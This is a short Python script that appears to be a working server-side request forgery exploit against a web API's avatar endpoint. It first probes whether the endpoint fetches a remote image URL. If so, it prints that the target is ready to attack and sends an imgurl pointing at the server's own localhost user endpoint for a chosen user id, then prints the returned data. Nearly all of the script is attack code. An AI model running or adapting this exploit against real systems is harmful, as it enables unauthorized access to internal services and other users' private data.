import requests

url = input("Enter URL :: ").rstrip("/")
token = input("Enter token :: ")

def ssrf(url, token):
    header = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }

    hostname = "https://via.placeholder.com/150"

    data = {
        "imgurl": hostname
    }

    try:
        res = requests.post(
            f"{url}/api/auth/avatar",
            headers=header,
            json=data,
            timeout=10
        )

        status = res.status_code
        body = res.text

        return status, body, res

    except requests.RequestException as e:
        return None, str(e), None


status, body, res = ssrf(url, token)

print("Status:", status)
print("Body:", body)


def isready(status):

    if status == 200:
        print(f"YESS IS RESDYY RO ATTAXK STATUS {status}")
        print("by defender bash_karan..")
        id = input("inter a user id :: ")

        def attack(url, token, id):
            hostname = "https://via.placeholder.com/150"
            header = {
                "Authorization": f"Bearer {token}",
                "Content-Type": "application/json"
            }

            data = {
             "imgurl": hostname
            }

            ares = requests.post(
               f"{url}/api/auth/avatar",
               headers=header,
               json={"imgurl": f"http://localhost:8000/api/auth/user/{id}"},
               timeout=10
            )
            Astatus = ares.status_code
            Abody = ares.text

            if Astatus == 200:
                print("statys is :: ", Astatus)
                print("Abody is :: ", Abody)
                print("test :: ", ares)
            else:
                print("statys is :: ", Astatus)
                print("Abody is :: ", Abody)
                print("test :: ", ares)

        attack(url, token, id)

    else:
        print("status is :: ", status)


statusresult = isready(status)
